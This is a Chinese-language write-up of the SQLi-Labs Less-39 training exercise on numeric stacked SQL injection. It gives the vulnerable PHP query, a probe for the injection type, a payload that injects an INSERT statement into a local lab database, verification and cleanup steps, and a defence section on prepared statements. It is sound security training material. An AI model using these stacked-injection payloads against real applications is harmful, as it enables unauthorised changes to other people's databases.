# SQLi-Labs Less-39 数字型堆叠注入 通关笔记

> L38 是字符型堆叠，L39 是**数字型**堆叠。
>
> 少一个引号，多一种闭合判断。

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-39 (Stacked Query - Numeric) |
| 地址 | `http://localhost/sqli-labs/Less-39/` |
| 参数 | GET `id` |
| 类型 | **数字型** + 堆叠 |
| 回显位 | ❌ 没有 |

---

## 二、后台代码

```php
$sql = "SELECT * FROM users WHERE id=$id LIMIT 0,1";

if (mysqli_multi_query($con1, $sql)) {
    // ...
} else {
    print_r(mysqli_error($con1));   // ★ 会打印错误
}
```

### 2.1 和 L38 的差别

| | L38 | **L39** |
| --- | --- | --- |
| 闭合 | `'` | **无（数字型）** |
| 报错输出 | ✅ | ✅ |

---

## 三、我的解题步骤

### 步骤 1：判断类型

```
?id=1'
```

**报错。**

```
?id=1 -- 
```

**如果正常 → 数字型。**

**（L39 是 `id=$id`，加引号一定报错。）**

### 步骤 2：堆叠插入

```
?id=1; insert into users(id,username,password) values(96,0x733339,0x733339) -- 
```

> `0x733339` = `s39`

**页面：空白（不回显）。**

**数据库里确实多了一行：**

```
id=96, username=s39
```

**我实测确认过。**

### 步骤 3：验证与清理

```sql
-- 用 Less-1 查
http://localhost/sqli-labs/Less-1/?id=96

-- 或直接连数据库
select * from security.users where id=96;

-- 清理
delete from security.users where id=96;
```

---

## 四、原理分析

### 4.1 数字型的堆叠写法

**因为没有引号，`;` 可以直接接在数字后面：**

```sql
SELECT * FROM users WHERE id=1; INSERT INTO users VALUES(...) -- 
```

**后面的 `-- ` 用来注释掉模板自带的 `' LIMIT 0,1`。**

> 注意：数字型其实没有 `'`，但模板末尾有 `LIMIT 0,1`，注释掉更干净。

### 4.2 全流程

```
? id=1;
  ↑
你的数字
      ↓
  ; insert into ...   ← 第二条语句
      ↓
  --                  ← 注释掉 LIMIT
```

---

## 五、踩坑

### 坑 1：多加了引号

**数字型加 `'` 会报错。**

**先判断类型再决定要不要引号。**

### 坑 2：以为页面空白就是失败

**堆叠注入不回显。**

**要去数据库里验证。**

### 坑 3：`;` 后面没空格

**写 `; insert` 更稳。**

---

## 六、防御

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE id=? LIMIT 0,1");
$stmt->bind_param('i', $id);
$stmt->execute();
```

**预编译不支持多语句。**

**外加：数据库账号只给 SELECT 权限。**

---

## 七、总结

| 要点 | 内容 |
| --- | --- |
| 类型 | 数字型 |
| 堆叠 | `; insert ... -- ` |
| 回显 | 无 |
| 验证 | 查数据库 |

**一句话**：

> **L39 = L38 去掉引号——数字型的堆叠更"顺"，因为不用闭合。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [PHP: mysqli_multi_query](https://www.php.net/manual/zh/mysqli.multi-query.php)
